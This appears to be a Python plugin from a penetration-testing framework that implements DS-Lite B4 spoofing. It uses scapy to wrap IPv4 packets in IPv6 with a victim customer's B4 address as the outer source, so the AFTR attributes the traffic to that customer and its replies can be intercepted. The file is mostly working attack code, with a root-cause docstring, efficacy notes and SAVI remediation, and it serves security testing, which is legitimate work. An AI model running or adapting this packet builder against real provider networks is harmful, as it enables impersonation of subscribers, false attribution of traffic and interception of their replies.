"""Spoofing a B4 from inside the access network (survey 5.2).

Root cause: a DS-Lite AFTR identifies a customer solely by the OUTER IPv6 source address
of the softwire packet (RFC 6333 Sec 6.6), and RFC 6333 defines no authentication of the
softwire endpoint. An attacker on the provider's access segment can therefore encapsulate
its own IPv4 packets in IPv6 using a *real* B4's IPv6 address as the outer source; the
AFTR decapsulates, runs its CGN NAT44, forwards, and sends the replies back to the real
B4 - so traffic is attributed to another customer (attribution/repudiation) and, on a
shared segment, the replies can be intercepted. Measured in Al-Azzawi & Lencse
(Electronics 2023, Sec 7.2.1): the reply reached both the victim B4's client and the
sniffing attacker. The fix is source-address validation in the access network (SAVI,
RFC 7039), which RFC 6333's own inner-source checks do not provide.
"""
from __future__ import annotations

from scapy.layers.inet import ICMP, IP, TCP, UDP
from scapy.layers.inet6 import IPv6
from scapy.packet import Raw

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class B4Spoof(AttackPlugin):
    id = "dslite-b4-spoof"
    name = "DS-Lite B4 spoofing (softwire injection)"
    category = "dslite"
    aliases = ("b4-spoof", "dslite-spoof")
    description = (
        "Encapsulate IPv4 in IPv6 using a real B4's IPv6 address as the outer source so "
        "the AFTR attributes the traffic to that customer and returns replies to it (MITM)."
    )
    survey_ref = "5.2"
    rfc_refs = ("RFC 6333 Sec 6.6", "RFC 7039", "RFC 6620", "RFC 7513")
    efficacy = (
        "Works only from inside the access network where the AFTR trusts the B4 IPv6 source "
        "without SAVI/source validation (RFC 6620, RFC 7513); per-subscriber binding or SAVI "
        "defeats it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("aftr", "AFTR softwire IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("b4", "victim B4's IPv6 address to spoof as the outer source",
                         default="2001:db8:b4::2"),
            PluginOption("inner-src", "inner IPv4 source (the customer's private address)",
                         default="192.168.1.100"),
            PluginOption("inner-dst", "inner IPv4 destination (the IPv4 server)",
                         default="203.0.113.1"),
            PluginOption("proto", "inner transport", default="tcp-syn",
                         choices=["tcp-syn", "udp", "icmp"]),
            PluginOption("dport", "inner destination port", default=80, type=int),
            PluginOption("aftr-mac", "explicit AFTR/next-hop MAC (skips ND resolution)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        aftr = ctx.opt("aftr", "2001:db8:a::1")
        b4 = ctx.opt("b4", "2001:db8:b4::2")
        isrc = ctx.opt("inner-src", "192.168.1.100")
        idst = ctx.opt("inner-dst", "203.0.113.1")
        dport = int(ctx.opt("dport", 80))
        proto = ctx.opt("proto", "tcp-syn")

        if proto == "udp":
            inner = IP(src=isrc, dst=idst) / UDP(sport=40000, dport=dport) / Raw(b"\x00" * 8)
        elif proto == "icmp":
            inner = IP(src=isrc, dst=idst) / ICMP()
        else:
            inner = IP(src=isrc, dst=idst) / TCP(sport=40000, dport=dport, flags="S")

        nmac = wire.peer_mac(aftr, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("aftr-mac"))
        # IPv6 / IPv4 => outer Next Header 4 (IPv4), the DS-Lite softwire encapsulation.
        return [wire.ether_for(aftr, src_mac, nmac) / IPv6(src=b4, dst=aftr) / inner]

    def remediation(self) -> str:
        return (
            "Deploy source-address validation on the access network (SAVI, RFC 7039; "
            "FCFS SAVI RFC 6620 for SLAAC B4s, SAVI-DHCP RFC 7513 for DHCP B4s) so a B4's "
            "IPv6 source cannot be forged; RFC 6333's inner-source checks do not stop this."
        )
